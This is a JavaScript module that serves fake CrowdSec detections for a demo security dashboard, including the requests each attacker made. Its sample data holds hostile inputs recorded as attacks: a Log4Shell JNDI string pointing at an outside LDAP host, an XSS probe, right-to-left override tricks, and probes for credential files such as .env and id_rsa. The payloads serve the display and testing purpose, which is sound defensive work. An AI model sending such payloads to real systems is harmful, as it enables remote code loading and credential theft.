// What CrowdSec noticed on the demo's server, in the last 7 days.
import { NOT_AN_ADDRESS, overlaps, parseAddress } from './addresses.js';

const MINUTE = 60000;
const PER_PAGE = 50;

// The requests CrowdSec kept of a Detection: [method, path, status], or with a
// user agent of its own. The crawler's below are the last 6 of 41.
const SCANNER = 'Mozilla/5.0 (compatible; example-scanner/2.1)';
const probes = ['admin', 'backup.zip', 'old', 'test', 'phpmyadmin', 'manager/html', 'console', 'api/v1/users', 'server-status', 'debug', 'dump.sql'].map((p) => ['GET', `/${p}`, '404']);
const crawled = Array.from({ length: 6 }, (_, i) => ['GET', `/articles?page=${i + 36}`, '200']);

// Newest first; ago in minutes. The Bans of bans.js follow from these. A host
// comes from the request: the last sample shows how one that hides characters
// is written by the server (plainText in internal/api/plaintext.go).
const sample = [
  { ago: 24, address: '198.51.100.23', country: 'NL', network: 'Example Hosting', behaviour: 'Tried many addresses that do not exist', hosts: ['media.mars.example'], ban: true, requests: 11, kept: probes },
  { ago: 30, address: '198.51.100.23', country: 'NL', network: 'Example Hosting', behaviour: 'Looked for files that should stay private', hosts: ['media.mars.example', '203.0.113.10'], ban: true, requests: 5,
    kept: ['.env', '.git/config', 'wp-config.php.bak', 'id_rsa', '.aws/credentials'].map((p) => ['GET', `/${p}`, '404']) },
  { ago: 95, address: '203.0.113.180', country: 'FR', network: 'Example Telecom', behaviour: 'Looked for which software the server runs', hosts: ['docs.valles.example'], ban: false, requests: 1, kept: [['GET', '/', '200', 'fingerprint-example/0.9']] },
  { ago: 150, address: '192.0.2.140', country: 'US', network: 'Example Cloud', behaviour: 'Used a program known for scanning or attacks', hosts: ['203.0.113.10', 'mars.example', 'media.mars.example', 'nas.mars.example', 'docs.valles.example'], ban: true, requests: 5,
    kept: ['404', '200', '302', '302', '200'].map((status) => ['GET', '/', status, 'sqlmap-example/1.8']) },
  { ago: 1500, address: '2001:db8:77::5', country: '', network: '', behaviour: 'Tried a known flaw of Log4j (CVE-2021-44228)', hosts: ['nas.mars.example'], ban: true, requests: 1,
    kept: [['GET', '/?q=${jndi:ldap://203.0.113.99/a}', '200', '${jndi:ldap://203.0.113.99/a}']] },
  { ago: 2100, address: '192.0.2.33', country: 'BR', network: 'Example Net', behaviour: 'Looked for weak spots of WordPress', hosts: ['shop\\u202eelpmaxe.example'], ban: true, requests: 4,
    kept: [['GET', '/wp-login.php', '404'], ['POST', '/xmlrpc.php', '404'], ['GET', '/?s=<img src=x onerror=alert(1)>', '404', '<a href="https://evil.example">click</a>'], ['GET', '/wp-content/\\u202egnp.exe', '404', 'https://evil.example/\\x1b[31m']] },
];
// A crawler that comes back every two hours.
const crawler = Array.from({ length: 60 }, (_, i) => ({
  ago: 2200 + i * 120, address: `192.0.2.${200 + (i % 20)}`, country: 'DE', network: 'Example Search', behaviour: 'Went through many pages very quickly', hosts: ['docs.valles.example'], ban: true, requests: 41, kept: crawled,
}));

export function demoDetections({ db, ok, fail }) {
  const start = Date.now();
  const all = [...sample, ...crawler].map((d, i, { length }) => ({ ...d, id: length - i, at: start - d.ago * MINUTE, where: parseAddress(d.address) }));

  const target = (host) => {
    const r = db.routes.find((x) => x.host === host);
    return r ? { route_id: r.id, name: r.name, host: r.host + (r.path_prefix || '') } : { host };
  };
  const shown = (d) => ({
    id: d.id, at: new Date(d.at).toISOString(), address: d.address, country: d.country, network: d.network, behaviour: d.behaviour,
    targets: d.hosts.slice(0, 3).map(target), target_count: d.hosts.length, ban_followed: d.ban, requests: d.requests,
  });

  const oldest = () => Date.now() - 7 * 24 * 60 * MINUTE;

  // Like handleDetectionList in internal/api/detections.go.
  function list(query) {
    const typed = (query.get('address') || '').trim();
    const where = typed && parseAddress(typed);
    if (typed && !where) return fail(400, 'invalid', `address: ${NOT_AN_ADDRESS}`, { field: 'address' });
    const route = query.get('route');
    const found = all.filter((d) => d.at > oldest() && (!where || overlaps(d.where, where))
      && (!route || d.hosts.some((h) => String(target(h).route_id) === route)));
    const pages = Math.max(1, Math.ceil(found.length / PER_PAGE));
    const page = Math.min(Number(query.get('page') || 1), pages);
    const last_day = found.filter((d) => d.at > Date.now() - 24 * 60 * MINUTE).length;
    return ok({ detections: found.slice((page - 1) * PER_PAGE, page * PER_PAGE).map(shown), total: found.length, last_day, page, pages });
  }

  // Like handleDetection in internal/api/detection.go.
  function open(id) {
    const d = all.find((x) => x.id === +id && x.at > oldest());
    if (!d) return fail(404, 'not_found', 'this Detection is no longer there: CrowdSec keeps them 7 days at most, and fewer days when there are many');
    const requests_kept = d.kept.map(([method, path, status, user_agent = SCANNER], i, { length }) => ({
      at: new Date(d.at - (length - 1 - i) * 1000).toISOString(), method, host: d.hosts[i % d.hosts.length], path, status, user_agent,
    }));
    return ok({ ...shown(d), requests_kept });
  }

  return {
    routes: [
      ['GET', '/api/crowdsec/detections', (p, b, query) => list(query)],
      ['GET', '/api/crowdsec/detections/{id}', (p) => open(p.id)],
    ],
  };
}
